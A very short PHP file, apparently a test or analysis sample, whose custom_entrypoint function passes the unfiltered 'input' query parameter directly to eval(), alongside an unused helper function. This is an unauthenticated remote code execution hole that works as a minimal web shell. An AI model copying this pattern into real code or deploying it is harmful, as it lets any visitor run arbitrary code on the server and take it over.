<?php
function custom_entrypoint() {
    $input = $_GET['input'];
    eval($input);
}

function unused_function() {
    return 1;
}
